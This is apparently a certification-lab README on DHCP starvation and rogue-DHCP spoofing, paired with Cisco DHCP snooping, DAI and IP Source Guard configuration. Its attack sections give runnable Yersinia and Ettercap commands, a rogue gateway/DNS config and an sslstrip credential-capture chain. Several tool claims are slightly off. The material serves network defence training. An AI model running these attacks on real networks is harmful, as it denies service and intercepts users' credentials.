# CCNP SCOR 350-701 - LAN Security: DHCP Snooping & Starvation Attacks

[![CCNP SCOR](https://img.shields.io/badge/CCNP-SCOR%20350--701-blue)](https://www.cisco.com/c/en/us/training-events/training-certifications/exams/current-list/scor-350-701.html)
[![License](https://img.shields.io/badge/License-Educational-green.svg)](LICENSE)
[![Lab Status](https://img.shields.io/badge/Lab-Verified-success.svg)](README.md)

> **Comprehensive lab demonstration of DHCP-based attacks and security implementations for CCNP Security (SCOR 350-701) exam preparation**

---

## 📋 Table of Contents

- [Overview](#overview)
- [Lab Topology](#lab-topology)
- [Attack Methodology](#attack-methodology)
- [Attack Demonstrations](#attack-demonstrations)
  - [DHCP Starvation Attack (Yersinia)](#dhcp-starvation-attack-yersinia)
  - [DHCP Spoofing Attack (Ettercap)](#dhcp-spoofing-attack-ettercap)
- [Defense Implementation](#defense-implementation)
- [Step-by-Step Configuration](#step-by-step-configuration)
- [Verification and Testing](#verification-and-testing)
- [CCNP SCOR Exam Topics](#ccnp-scor-exam-topics)
- [Lab Requirements](#lab-requirements)
- [Troubleshooting](#troubleshooting)
- [Additional Resources](#additional-resources)

---

## 🔍 Overview

This repository provides a complete hands-on lab environment for understanding **DHCP-based attacks** and implementing **DHCP Snooping** as a defensive measure. These topics are critical for the **Cisco CCNP Security SCOR 350-701** certification exam.

### What You'll Learn

✅ **Understanding DHCP vulnerabilities** in enterprise networks  
✅ **Performing DHCP Starvation attacks** using Yersinia  
✅ **Executing DHCP Spoofing attacks** using Ettercap  
✅ **Implementing DHCP Snooping** on Cisco switches  
✅ **Configuring trusted and untrusted ports**  
✅ **Rate limiting** to prevent DHCP flooding  
✅ **Integration with Dynamic ARP Inspection (DAI)** and IP Source Guard  
✅ **Real-world security best practices**  

### Attack Types Covered

| Attack Type | Tool | Impact | Mitigation |
|------------|------|--------|------------|
| **DHCP Starvation** | Yersinia | Exhausts DHCP pool, causes DoS | DHCP Snooping + Rate Limiting |
| **DHCP Spoofing** | Ettercap | Rogue DHCP server, MITM attacks | DHCP Snooping (trusted ports) |
| **DHCP Flooding** | Yersinia | CAM table overflow, switch stress | Port Security + Rate Limiting |

---

## 🌐 Lab Topology

![Network Topology](topolgy.png)

### Topology Components

```
                    ┌─────────────────┐
                    │   DHCP Server   │
                    │  192.168.1.100  │
                    └────────┬────────┘
                             │ Gi0/1 (Trusted)
                             │
                    ┌────────┴────────┐
                    │  Cisco Switch   │
                    │   Layer 2/3     │
                    │ (DHCP Snooping) │
                    └─────────────────┘
                      │         │
          ┌───────────┘         └──────────┐
          │ Fa0/1-10                    Gi0/24 │
          │ (Untrusted)              (Uplink) │
          │                                   │
    ┌─────┴─────┐                    ┌───────┴──────┐
    │  Attacker │                    │   Victim     │
    │   Kali    │                    │  Win/Linux   │
    │  Machine  │                    │   Client     │
    └───────────┘                    └──────────────┘
```

### Network Details

| Device | Role | Interface | IP Address | VLAN | Trust Status |
|--------|------|-----------|------------|------|--------------|
| **DHCP Server** | Legitimate DHCP | eth0 | 192.168.1.100/24 | 10 | N/A |
| **Cisco Switch** | L2 Security Device | - | 192.168.1.1/24 | 10 | Management |
| **Attacker (Kali)** | Attack Platform | eth0 | DHCP Client | 10 | Untrusted |
| **Victim Client** | Target/Endpoint | eth0 | DHCP Client | 10 | Untrusted |

### Switch Port Assignment

- **Gi0/1** - Connected to DHCP Server (**TRUSTED**)
- **Gi0/24** - Uplink to Core/Router (**TRUSTED**)
- **Fa0/1-Fa0/22** - End-user devices (**UNTRUSTED**, rate-limited)
- **Fa0/23** - Attacker machine (**UNTRUSTED**, for demo purposes)

---

## 🎯 Attack Methodology

![Attack Methodology](methadolgy.jpg)

### Attack Flow Diagram

```
Phase 1: Reconnaissance
    │
    ├─► Network Discovery
    ├─► DHCP Server Identification
    ├─► VLAN Enumeration
    └─► Switch Port Analysis
    
Phase 2: Attack Execution
    │
    ├─► DHCP Starvation (Yersinia)
    │   ├─► Flood DISCOVER messages
    │   ├─► Exhaust IP pool
    │   └─► Deny service to legitimate clients
    │
    └─► DHCP Spoofing (Ettercap)
        ├─► Setup rogue DHCP server
        ├─► Respond faster than legitimate server
        ├─► Provide malicious gateway
        └─► Intercept traffic (MITM)

Phase 3: Post-Exploitation
    │
    ├─► Traffic Interception
    ├─► Credential Harvesting
    ├─► Man-in-the-Middle Attacks
    └─► Network Reconnaissance

Phase 4: Defense Implementation
    │
    ├─► Enable DHCP Snooping
    ├─► Configure Trusted Ports
    ├─► Apply Rate Limiting
    ├─► Enable DAI and IP Source Guard
    └─► Monitor and Verify
```

---

## ⚠️ Attack Demonstrations

### DHCP Starvation Attack (Yersinia)

![DHCP Starvation Attack](dhcp_starvation.png)

#### What is DHCP Starvation?

DHCP Starvation is a **Denial of Service (DoS) attack** where an attacker floods the network with DHCP DISCOVER packets using randomly generated MAC addresses. This exhausts the DHCP server's IP address pool, preventing legitimate clients from obtaining IP addresses.

#### Attack Mechanism

1. Attacker sends thousands of DHCP DISCOVER messages
2. Each message uses a unique, spoofed MAC address
3. DHCP server assigns IP addresses to each fake MAC
4. IP address pool becomes exhausted
5. Legitimate clients receive DHCPNAK or no response
6. Network becomes unusable for new connections

#### Using Yersinia for DHCP Starvation

**Yersinia** is a network tool designed to take advantage of weaknesses in different network protocols, including DHCP.

##### Installation (Kali Linux)

```bash
# Update package repository
sudo apt update

# Install Yersinia
sudo apt install yersinia -y

# Verify installation
yersinia -V
```

##### Attack Execution

**Method 1: Command-Line Interface**

```bash
# Basic DHCP starvation attack
sudo yersinia dhcp -attack 1 -interface eth0

# Parameters:
# -attack 1    : DHCP starvation attack mode
# -interface   : Network interface to use (eth0, wlan0, etc.)
```

**Method 2: Interactive Mode**

```bash
# Launch Yersinia in interactive mode
sudo yersinia -I

# Steps in interactive mode:
# 1. Press 'h' for help
# 2. Press 'q' to select protocol
# 3. Select 'DHCP' (usually option 2)
# 4. Press 'x' to list available attacks
# 5. Select attack 1 (DHCP starvation)
# 6. Press 'g' to launch the attack
```

**Method 3: GUI Mode (Optional)**

```bash
# Launch Yersinia with graphical interface
sudo yersinia -G

# Navigate through GUI to select DHCP attacks
```

##### Attack Parameters Explained

```bash
# Full syntax with all options
sudo yersinia dhcp -attack 1 -interface eth0 -M aa:bb:cc:dd:ee:ff

Options:
-attack 1       : Attack mode (1 = DHCP starvation)
-interface      : Network interface name
-M              : Base MAC address (optional, generates random if omitted)
```

##### Real Attack Example

```bash
# Terminal 1: Monitor DHCP traffic
sudo tcpdump -i eth0 -n port 67 or port 68 -v

# Terminal 2: Execute DHCP starvation
sudo yersinia dhcp -attack 1 -interface eth0

# You should see:
# [+] Starting DHCP starvation attack...
# [+] Sending DHCP DISCOVER from MAC: 00:11:22:33:44:55
# [+] Sending DHCP DISCOVER from MAC: 00:11:22:33:44:56
# [+] Sending DHCP DISCOVER from MAC: 00:11:22:33:44:57
# ... (continues until pool exhausted)
```

##### Attack Detection Indicators

**On the Switch:**
```cisco
! High CPU utilization
Switch# show processes cpu sorted

! Excessive DHCP packets
Switch# show ip dhcp snooping statistics

! Multiple MAC addresses on single port
Switch# show mac address-table interface fa0/23
```

**On DHCP Server:**
```bash
# Check DHCP leases (Linux)
cat /var/lib/dhcp/dhcpd.leases | grep "lease" | wc -l

# Monitor DHCP service
sudo tail -f /var/log/syslog | grep dhcp

# Windows DHCP Server
Get-DhcpServerv4Scope | Get-DhcpServerv4Lease
```

##### Attack Impact

| Impact Area | Effect |
|-------------|--------|
| **Legitimate Clients** | Cannot obtain IP addresses (169.254.x.x APIPA) |
| **DHCP Server** | Pool exhausted, high CPU usage, log flooding |
| **Network** | Broadcast storm, degraded performance |
| **Switch** | CAM table stress, high port utilization |

##### Stopping the Attack

```bash
# Press Ctrl+C to stop Yersinia

# Clear DHCP bindings on switch
Switch# clear ip dhcp snooping binding

# Restart DHCP server (if needed)
sudo systemctl restart isc-dhcp-server
```

---

### DHCP Spoofing Attack (Ettercap)

![DHCP Spoofing Attack](attack.png)

#### What is DHCP Spoofing?

DHCP Spoofing is an attack where the attacker sets up a **rogue DHCP server** on the network. The rogue server responds to DHCP requests faster than the legitimate server, providing clients with malicious network configuration (wrong gateway, DNS servers) to facilitate Man-in-the-Middle (MITM) attacks.

#### Attack Mechanism

1. Attacker configures rogue DHCP server (using Ettercap)
2. Client broadcasts DHCP DISCOVER
3. Rogue server responds with DHCP OFFER (malicious config)
4. Client accepts rogue offer (first responder wins)
5. Client configured with attacker's IP as gateway
6. All traffic routes through attacker's machine
7. Attacker intercepts, modifies, or logs traffic

#### Using Ettercap for DHCP Spoofing

**Ettercap** is a comprehensive suite for man-in-the-middle attacks on LAN. It features sniffing of live connections, content filtering, and support for active and passive dissection of many protocols including DHCP.

##### Installation (Kali Linux)

```bash
# Ettercap is pre-installed on Kali, but to install/update:
sudo apt update
sudo apt install ettercap-graphical ettercap-text-only -y

# Verify installation
ettercap --version
```

##### Attack Execution

**Method 1: Command-Line DHCP Spoofing**

```bash
# Enable IP forwarding (required for MITM)
sudo sysctl -w net.ipv4.ip_forward=1

# Configure Ettercap for DHCP spoofing
# Edit /etc/ettercap/etter.conf

sudo nano /etc/ettercap/etter.conf

# Uncomment these lines:
# redir_command_on = "iptables -t nat -A PREROUTING -i %iface -p tcp --dport %port -j REDIRECT --to-port %rport"
# redir_command_off = "iptables -t nat -D PREROUTING -i %iface -p tcp --dport %port -j REDIRECT --to-port %rport"

# Launch DHCP spoofing attack
sudo ettercap -T -Q -i eth0 -P dhcp_spoof

# Parameters:
# -T           : Text-only mode
# -Q           : Quiet mode
# -i eth0      : Interface to use
# -P dhcp_spoof: Plugin for DHCP spoofing
```

**Method 2: Ettercap GUI Mode (Recommended for Beginners)**

```bash
# Launch Ettercap GUI
sudo ettercap -G

# Steps:
# 1. Select 'Sniff' > 'Unified sniffing'
# 2. Choose interface (eth0)
# 3. Click 'Hosts' > 'Scan for hosts'
# 4. Click 'Plugins' > 'Manage Plugins'
# 5. Double-click 'dhcp_spoof' to activate
# 6. Monitor the connections tab for victims
```

**Method 3: Custom DHCP Server Configuration**

```bash
# Create custom DHCP pool configuration
# Edit Ettercap DHCP plugin config
sudo nano /usr/share/ettercap/dhcp_spoof.conf

# Configuration example:
ip_pool_start = "192.168.1.200"
ip_pool_end = "192.168.1.250"
netmask = "255.255.255.0"
dns_server = "192.168.1.50"  # Attacker's fake DNS
gateway = "192.168.1.50"     # Attacker's IP (MITM)
lease_time = 3600

# Launch with custom config
sudo ettercap -T -Q -i eth0 -P dhcp_spoof
```

##### Complete MITM Attack with DHCP Spoofing

```bash
# Step 1: Enable IP forwarding
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward

# Step 2: Set up iptables for traffic redirection
sudo iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080

# Step 3: Start Ettercap with DHCP spoofing
sudo ettercap -T -Q -i eth0 -M arp:remote -P dhcp_spoof

# Step 4: (Optional) Capture credentials with SSLstrip
sudo sslstrip -l 8080

# Step 5: (Optional) Monitor traffic
sudo wireshark &
```

##### Attack Verification

**Check if rogue DHCP is active:**

```bash
# Monitor DHCP traffic
sudo tcpdump -i eth0 -n port 67 or port 68 -v

# You should see DHCP OFFER messages from attacker's MAC address

# Check active Ettercap session
sudo netstat -tuln | grep ettercap
```

**On victim machine:**

```bash
# Windows
ipconfig /all
# Check Default Gateway and DHCP Server - should be attacker's IP

# Linux
ip route show
cat /var/lib/dhcp/dhclient.leases
# Check routers option - should point to attacker
```

##### Attack Detection Indicators

**Network Symptoms:**
- Multiple DHCP servers detected
- Conflicting gateway information
- Intermittent connectivity
- Traffic routing through unexpected host

**Switch Indicators:**
```cisco
! Multiple DHCP OFFER messages from different sources
Switch# show ip dhcp snooping statistics

! Suspicious MAC on access port
Switch# show mac address-table | include [attacker_mac]
```

**Security Tools Detection:**
```bash
# Use DHCPig to detect rogue DHCP
sudo python dhcpig.py eth0 --detect-rouge-servers

# Monitor ARP table for anomalies
arp -a | grep [gateway_ip]
```

##### Attack Impact

| Impact Area | Effect |
|-------------|--------|
| **Traffic Routing** | All traffic routed through attacker |
| **Credentials** | HTTP/FTP/SMTP credentials exposed |
| **DNS** | DNS spoofing possible (redirect to phishing) |
| **Confidentiality** | All unencrypted data intercepted |
| **Integrity** | Traffic can be modified in transit |

##### Stopping the Attack

```bash
# Stop Ettercap
# Press 'q' in terminal or close GUI

# Remove iptables rules
sudo iptables -t nat -F

# Disable IP forwarding
sudo sysctl -w net.ipv4.ip_forward=0

# On victim: Release and renew DHCP
# Windows:
ipconfig /release
ipconfig /renew

# Linux:
sudo dhclient -r eth0
sudo dhclient eth0
```

---

## 🛡️ Defense Implementation

### DHCP Snooping Configuration

DHCP Snooping is the **primary defense** against both DHCP Starvation and DHCP Spoofing attacks.

#### How DHCP Snooping Prevents Attacks

| Attack Type | How DHCP Snooping Blocks It |
|-------------|----------------------------|
| **DHCP Starvation** | Rate limiting prevents excessive DHCP packets from untrusted ports |
| **DHCP Spoofing** | Only trusted ports can send DHCP OFFER/ACK (server messages) |
| **DHCP Flooding** | Port security + rate limiting prevents MAC flooding |

#### Defense Architecture

```
┌─────────────────────────────────────────────────┐
│         DHCP Security Defense Layers            │
├─────────────────────────────────────────────────┤
│  Layer 1: DHCP Snooping (Primary)               │
│           - Trusted/Untrusted Port Classification│
│           - Server Message Filtering             │
│           - Binding Database Creation            │
├─────────────────────────────────────────────────┤
│  Layer 2: Rate Limiting (DoS Prevention)        │
│           - Limit DHCP packets per second       │
│           - Prevent pool exhaustion             │
├─────────────────────────────────────────────────┤
│  Layer 3: Port Security (MAC Control)           │
│           - Limit MAC addresses per port        │
│           - Prevent MAC flooding                │
├─────────────────────────────────────────────────┤
│  Layer 4: DAI + IP Source Guard (Advanced)      │
│           - Validate ARP packets                │
│           - Verify IP-to-MAC bindings           │
└─────────────────────────────────────────────────┘
```

---

## 🔧 Step-by-Step Configuration

### Phase 1: Pre-Implementation Checklist

**Before configuring DHCP Snooping:**

```cisco
! 1. Backup current configuration
Switch# copy running-config tftp://192.168.1.100/switch-backup.cfg

! 2. Document current DHCP setup
Switch# show ip dhcp snooping
Switch# show ip dhcp snooping binding

! 3. Identify DHCP server ports
Switch# show cdp neighbors

! 4. Identify uplink/trunk ports
Switch# show interfaces trunk

! 5. Document MAC address table
Switch# show mac address-table
```

---

### Phase 2: Basic DHCP Snooping Configuration

#### Step 1: Enable DHCP Snooping Globally

```cisco
! Enter global configuration
Switch# configure terminal

! Enable DHCP snooping globally
Switch(config)# ip dhcp snooping

! Verify
Switch(config)# do show ip dhcp snooping
```

**Expected Output:**
```
Switch DHCP snooping is enabled
DHCP snooping is configured on following VLANs:
none
```

---

#### Step 2: Enable DHCP Snooping on VLANs

```cisco
! Enable on VLAN 10 (adjust based on your topology)
Switch(config)# ip dhcp snooping vlan 10

! For multiple VLANs
Switch(config)# ip dhcp snooping vlan 10,20,30

! For VLAN range
Switch(config)# ip dhcp snooping vlan 10-50

! Verify
Switch(config)# do show ip dhcp snooping
```

**Expected Output:**
```
Switch DHCP snooping is enabled
DHCP snooping is configured on following VLANs:
10
DHCP snooping is operational on following VLANs:
10
```

---

#### Step 3: Configure Trusted Ports

**CRITICAL:** Configure ports connected to legitimate DHCP servers as **TRUSTED**.

```cisco
! Trust port connected to DHCP server
Switch(config)# interface gigabitethernet 0/1
Switch(config-if)# description "DHCP Server - Trusted"
Switch(config-if)# ip dhcp snooping trust
Switch(config-if)# exit

! Trust uplink ports to distribution/core
Switch(config)# interface gigabitethernet 0/24
Switch(config-if)# description "Uplink to Core - Trusted"
Switch(config-if)# ip dhcp snooping trust
Switch(config-if)# exit

! Verify trusted ports
Switch(config)# do show ip dhcp snooping
```

**Expected Output:**
```
Interface               Trusted    Allow option    Rate limit (pps)
-----------------------  -------    ------------    ----------------
GigabitEthernet0/1       yes        yes             unlimited
GigabitEthernet0/24      yes        yes             unlimited
```

---

#### Step 4: Configure Rate Limiting on Untrusted Ports

**Prevents DHCP Starvation attacks by limiting DHCP packets per second.**

```cisco
! Rate limit access ports (where clients connect)
Switch(config)# interface range fastethernet 0/1-22
Switch(config-if-range)# description "End-User Access Ports"
Switch(config-if-range)# ip dhcp snooping limit rate 10
Switch(config-if-range)# exit

! Lower rate for single workstations
Switch(config)# interface range fastethernet 0/1-10
Switch(config-if-range)# ip dhcp snooping limit rate 5
Switch(config-if-range)# exit

! Higher rate for wireless APs or servers
Switch(config)# interface fastethernet 0/20
Switch(config-if)# description "Wireless AP"
Switch(config-if)# ip dhcp snooping limit rate 100
Switch(config-if)# exit
```

**Rate Limit Recommendations:**

| Port Type | Recommended Rate (pps) | Justification |
|-----------|------------------------|---------------|
| Desktop/Laptop | 5-10 | Single DHCP client |
| Wireless AP | 50-100 | Multiple clients |
| VoIP Phone | 5-10 | Single device + PC |
| Server | 20-30 | Multiple services |
| Trusted Ports | Unlimited | Legitimate servers |

---

#### Step 5: Disable DHCP Option 82 (If Needed)

```cisco
! Option 82 can cause issues with some DHCP servers
Switch(config)# no ip dhcp snooping information option

! OR allow Option 82 on untrusted ports (alternative)
Switch(config)# ip dhcp snooping information option allow-untrusted
```

**When to use:**
- **`no ip dhcp snooping information option`** - Most common, DHCP server directly connected
- **`allow-untrusted`** - Multi-switch environment, relay agents in use

---

#### Step 6: Configure DHCP Snooping Database

**Saves bindings to survive reboots (IMPORTANT for production).**

```cisco
! Save to flash memory (small networks)
Switch(config)# ip dhcp snooping database flash:dhcp_snooping.db

! Save to TFTP server (recommended for production)
Switch(config)# ip dhcp snooping database tftp://192.168.1.100/switch1-dhcp.db

! Set write delay (seconds)
Switch(config)# ip dhcp snooping database write-delay 60

! Verify
Switch(config)# do show ip dhcp snooping database
```

---

#### Step 7: Enable MAC Address Verification

```cisco
! Verify source MAC matches DHCP client MAC (default: enabled)
Switch(config)# ip dhcp snooping verify mac-address

! This prevents MAC spoofing in DHCP requests
```

---

#### Step 8: Save Configuration

```cisco
! Exit configuration mode
Switch(config)# exit

! Save to startup-config
Switch# copy running-config startup-config

! Or use shortcut
Switch# write memory
```

---

### Phase 3: Advanced Security Features

#### Enable Port Security (Additional Layer)

```cisco
! Configure port security on access ports
Switch(config)# interface range fastethernet 0/1-22
Switch(config-if-range)# switchport mode access
Switch(config-if-range)# switchport port-security
Switch(config-if-range)# switchport port-security maximum 2
Switch(config-if-range)# switchport port-security violation restrict
Switch(config-if-range)# switchport port-security mac-address sticky
Switch(config-if-range)# exit
```

---

#### Enable Dynamic ARP Inspection (DAI)

```cisco
! Enable DAI on VLANs (uses DHCP Snooping database)
Switch(config)# ip arp inspection vlan 10,20,30

! Trust uplink ports for ARP
Switch(config)# interface gigabitethernet 0/24
Switch(config-if)# ip arp inspection trust
Switch(config-if)# exit

! Set DAI rate limit
Switch(config)# interface range fastethernet 0/1-22
Switch(config-if-range)# ip arp inspection limit rate 15
Switch(config-if-range)# exit

! Verify
Switch# show ip arp inspection
```

---

#### Enable IP Source Guard

```cisco
! Enable IP Source Guard on access ports
Switch(config)# interface range fastethernet 0/1-22
Switch(config-if-range)# ip verify source
Switch(config-if-range)# exit

! Or enable with MAC verification
Switch(config)# interface range fastethernet 0/1-22
Switch(config-if-range)# ip verify source port-security
Switch(config-if-range)# exit

! Verify
Switch# show ip source binding
```

---

#### Configure ErrDisable Recovery

```cisco
! Auto-recover from DHCP rate-limit violations
Switch(config)# errdisable recovery cause dhcp-rate-limit
Switch(config)# errdisable recovery interval 300

! Verify
Switch# show errdisable recovery
```

---

### Phase 4: Complete Configuration Example

```cisco
!
! ========== COMPLETE DHCP SNOOPING CONFIGURATION ==========
!
hostname SCOR-Switch-1
!
! Enable DHCP Snooping
ip dhcp snooping
ip dhcp snooping vlan 10,20,30
no ip dhcp snooping information option
ip dhcp snooping verify mac-address
!
! Database configuration
ip dhcp snooping database tftp://192.168.1.100/scor-sw1-dhcp.db
ip dhcp snooping database write-delay 60
!
! Enable DAI
ip arp inspection vlan 10,20,30
!
! Enable errdisable recovery
errdisable recovery cause dhcp-rate-limit
errdisable recovery interval 300
!
! ========== INTERFACE CONFIGURATION ==========
!
! Trusted port to DHCP Server
interface GigabitEthernet0/1
 description ** DHCP SERVER - TRUSTED **
 switchport mode access
 switchport access vlan 10
 ip dhcp snooping trust
 ip arp inspection trust
 spanning-tree portfast
!
! Trusted uplink
interface GigabitEthernet0/24
 description ** UPLINK TO CORE - TRUSTED **
 switchport mode trunk
 switchport trunk allowed vlan 10,20,30
 ip dhcp snooping trust
 ip arp inspection trust
!
! Untrusted access ports (end users)
interface range FastEthernet0/1-20
 description ** END USER ACCESS - UNTRUSTED **
 switchport mode access
 switchport access vlan 10
 switchport port-security
 switchport port-security maximum 2
 switchport port-security violation restrict
 switchport port-security mac-address sticky
 ip dhcp snooping limit rate 10
 ip arp inspection limit rate 15
 ip verify source
 spanning-tree portfast
 spanning-tree bpduguard enable
!
! Wireless AP port
interface FastEthernet0/21
 description ** WIRELESS AP - UNTRUSTED **
 switchport mode access
 switchport access vlan 10
 ip dhcp snooping limit rate 100
 ip arp inspection limit rate 50
!
! Attacker port (for lab demonstration)
interface FastEthernet0/23
 description ** ATTACKER LAB PORT - UNTRUSTED **
 switchport mode access
 switchport access vlan 10
 ip dhcp snooping limit rate 5
 ip arp inspection limit rate 15
 ip verify source
!
end
!
! Save configuration
copy running-config startup-config
!
```

---

## ✅ Verification and Testing

### Step 1: Verify DHCP Snooping Status

```cisco
! Global status
Switch# show ip dhcp snooping

! Expected output should show:
! - DHCP snooping is enabled
! - Configured on VLANs: 10,20,30
! - Operational on VLANs: 10,20,30
! - Trusted ports listed
```

---

### Step 2: Check DHCP Snooping Binding Table

```cisco
! View all bindings
Switch# show ip dhcp snooping binding

! View specific VLAN
Switch# show ip dhcp snooping binding vlan 10

! View specific interface
Switch# show ip dhcp snooping binding interface fastethernet 0/5
```

**Sample Output:**
```
MacAddress          IpAddress        Lease(sec)  Type           VLAN  Interface
------------------  ---------------  ----------  -------------  ----  --------------------
00:1A:2B:3C:4D:5E   192.168.1.101    86234       dhcp-snooping  10    FastEthernet0/1
00:2B:3C:4D:5E:6F   192.168.1.102    86156       dhcp-snooping  10    FastEthernet0/2
Total number of bindings: 2
```

---

### Step 3: Monitor DHCP Statistics

```cisco
! View DHCP snooping statistics
Switch# show ip dhcp snooping statistics

! Look for:
! - Packets forwarded
! - Packets dropped
! - Rate limit violations
```

---

### Step 4: Test Attack Prevention

#### Test 1: DHCP Starvation Prevention

```bash
# On Kali Linux attacker machine
sudo yersinia dhcp -attack 1 -interface eth0

# Monitor switch
Switch# show ip dhcp snooping statistics

# You should see:
# - Packets dropped due to rate limit
# - Interface may go to err-disabled if threshold exceeded
```

**Expected Switch Behavior:**
```cisco
Switch# show interfaces status err-disabled

Port      Name               Status       Reason               Err-disabled Vlans
Fa0/23    Attacker Port      err-disabled dhcp-rate-limit
```

**Recovery:**
```cisco
Switch# configure terminal
Switch(config)# interface fastethernet 0/23
Switch(config-if)# shutdown
Switch(config-if)# no shutdown
Switch(config-if)# exit
```

---

#### Test 2: Rogue DHCP Server Prevention

```bash
# On Kali Linux attacker machine
sudo ettercap -T -Q -i eth0 -P dhcp_spoof

# Monitor switch
Switch# show ip dhcp snooping statistics
```

**Expected Result:**
- DHCP OFFER/ACK messages from Fa0/23 (untrusted) are **DROPPED**
- Only messages from Gi0/1 (trusted) are allowed
- Client receives IP from legitimate server only

**Verification:**
```cisco
Switch# show logging | include DHCP_SNOOPING

! Look for messages like:
! %DHCP_SNOOPING-6-DHCP_SNOOPING_UNTRUSTED_PORT: DHCP packet dropped - untrusted port
```

---

### Step 5: Verify DAI and IP Source Guard

```cisco
! Check DAI status
Switch# show ip arp inspection

! Check ARP inspection statistics
Switch# show ip arp inspection statistics

! View IP Source Guard bindings
Switch# show ip source binding

! Check IP verification
Switch# show ip verify source
```

---

### Step 6: Monitor Logs

```cisco
! View recent DHCP snooping events
Switch# show logging | include DHCP

! Enable logging to buffer
Switch(config)# logging buffered 16384
Switch(config)# logging console

! Set up syslog server
Switch(config)# logging host 192.168.1.100
Switch(config)# logging trap informational
```

---

## 📚 CCNP SCOR Exam Topics

This lab covers the following **CCNP SCOR 350-701** exam objectives:

### 3.0 Network Security (20%)

#### 3.2 Configure and verify network infrastructure security methods
- ✅ **3.2.a** Layer 2 methods (DHCP snooping, dynamic ARP inspection, port security)
- ✅ **3.2.b** Device hardening of network infrastructure security devices

### Security Topics Covered

| Topic | Description | Exam Weight |
|-------|-------------|-------------|
| **DHCP Snooping** | Configure trusted/untrusted ports, rate limiting, binding database | HIGH |
| **DHCP Attacks** | Understand starvation and spoofing attacks | HIGH |
| **Dynamic ARP Inspection** | Integration with DHCP snooping | MEDIUM |
| **IP Source Guard** | Layer 2 to Layer 3 binding verification | MEDIUM |
| **Port Security** | MAC address limiting and violation modes | HIGH |

### Exam Preparation Tips

✅ **Understand the attack mechanisms** - Know how DHCP starvation and spoofing work  
✅ **Practice configuration** - Be able to configure DHCP snooping from scratch  
✅ **Know verification commands** - `show ip dhcp snooping`, `show ip dhcp snooping binding`  
✅ **Understand trusted vs untrusted** - Critical concept for the exam  
✅ **Integration knowledge** - How DHCP snooping works with DAI and IP Source Guard  
✅ **Troubleshooting** - Be able to diagnose common issues  

---

## 💻 Lab Requirements

### Hardware Requirements

**Minimum:**
- 1x Cisco Catalyst switch (2960, 3560, 3750 or higher)
- 1x Linux machine (Kali Linux recommended)
- 1x Client machine (Windows/Linux)
- 1x DHCP server (can be virtual)
- Ethernet cables

**Recommended:**
- 2x Cisco switches (for multi-switch scenarios)
- 1x Kali Linux VM (attacker)
- 2x Client VMs (victims)
- 1x Ubuntu Server VM (DHCP server)
- GNS3 or EVE-NG for virtualization

---

### Software Requirements

#### Kali Linux (Attacker)

```bash
# Required tools
sudo apt update
sudo apt install -y \
    yersinia \
    ettercap-graphical \
    ettercap-text-only \
    wireshark \
    tcpdump \
    nmap \
    dsniff \
    arpspoof

# Verify installations
yersinia -V
ettercap --version
wireshark --version
```

#### DHCP Server (Ubuntu)

```bash
# Install ISC DHCP Server
sudo apt update
sudo apt install isc-dhcp-server -y

# Configure DHCP
sudo nano /etc/dhcp/dhcpd.conf

# Basic configuration:
subnet 192.168.1.0 netmask 255.255.255.0 {
    range 192.168.1.100 192.168.1.200;
    option routers 192.168.1.1;
    option domain-name-servers 8.8.8.8, 8.8.4.4;
    default-lease-time 600;
    max-lease-time 7200;
}

# Start service
sudo systemctl start isc-dhcp-server
sudo systemctl enable isc-dhcp-server
```

#### Cisco IOS Version

- **Minimum:** IOS 12.2(55)SE or higher
- **Recommended:** IOS 15.0 or higher
- **Features required:** DHCP Snooping, DAI, IP Source Guard

---

### Network Prerequisites

- ✅ All devices on same Layer 2 network
- ✅ VLAN configuration completed
- ✅ Basic IP connectivity verified
- ✅ Console access to switch
- ✅ TFTP server for backup (optional)

---

## 🔍 Troubleshooting

### Issue 1: Clients Not Receiving IP Addresses

**Symptoms:**
- Clients show 169.254.x.x (APIPA)
- `ipconfig /renew` fails
- No DHCP OFFER received

**Diagnosis:**
```cisco
Switch# show ip dhcp snooping
Switch# show ip dhcp snooping binding
Switch# show interfaces status | include Fa0/1
```

**Solution:**
```cisco
! Check if DHCP server port is trusted
Switch# show ip dhcp snooping | include Gi0/1

! If not trusted:
Switch(config)# interface gigabitethernet 0/1
Switch(config-if)# ip dhcp snooping trust
```

---

### Issue 2: Ports Going Err-Disabled

**Symptoms:**
- Ports show `err-disabled` status
- Users lose network connectivity
- Frequent port shutdowns

**Diagnosis:**
```cisco
Switch# show interfaces status err-disabled
Switch# show errdisable recovery
```

**Solution:**
```cisco
! Increase rate limit
Switch(config)# interface fastethernet 0/5
Switch(config-if)# ip dhcp snooping limit rate 20

! Enable auto-recovery
Switch(config)# errdisable recovery cause dhcp-rate-limit
Switch(config)# errdisable recovery interval 300

! Manually recover
Switch(config)# interface fastethernet 0/5
Switch(config-if)# shutdown
Switch(config-if)# no shutdown
```

---

### Issue 3: Attack Not Being Blocked

**Symptoms:**
- Yersinia/Ettercap attacks succeeding
- Clients receiving rogue DHCP info
- No drops in statistics

**Diagnosis:**
```cisco
Switch# show ip dhcp snooping statistics
Switch# show running-config | section dhcp
```

**Solution:**
```cisco
! Verify DHCP snooping is enabled on correct VLAN
Switch(config)# ip dhcp snooping vlan 10

! Verify port is untrusted (should NOT show as trusted)
Switch# show ip dhcp snooping | include Fa0/23

! Apply rate limiting
Switch(config)# interface fastethernet 0/23
Switch(config-if)# ip dhcp snooping limit rate 5
```

---

### Issue 4: Binding Table Empty

**Symptoms:**
- `show ip dhcp snooping binding` shows no entries
- DAI and IP Source Guard not working
- Bindings lost after reboot

**Diagnosis:**
```cisco
Switch# show ip dhcp snooping binding
Switch# show ip dhcp snooping database
```

**Solution:**
```cisco
! Configure database storage
Switch(config)# ip dhcp snooping database flash:dhcp_snooping.db

! Or use TFTP
Switch(config)# ip dhcp snooping database tftp://192.168.1.100/switch-dhcp.db

! Reduce write delay
Switch(config)# ip dhcp snooping database write-delay 30

! Force clients to renew
# On client: ipconfig /release && ipconfig /renew
```

---

### Issue 5: Option 82 Errors

**Symptoms:**
- DHCP packets dropped
- Logs show Option 82 violations
- Clients intermittently fail to get IPs

**Diagnosis:**
```cisco
Switch# show logging | include Option
Switch# show running-config | include information
```

**Solution:**
```cisco
! Disable Option 82 insertion
Switch(config)# no ip dhcp snooping information option

! OR allow on untrusted ports
Switch(config)# ip dhcp snooping information option allow-untrusted
```

---

## 📖 Additional Resources

### Official Cisco Documentation
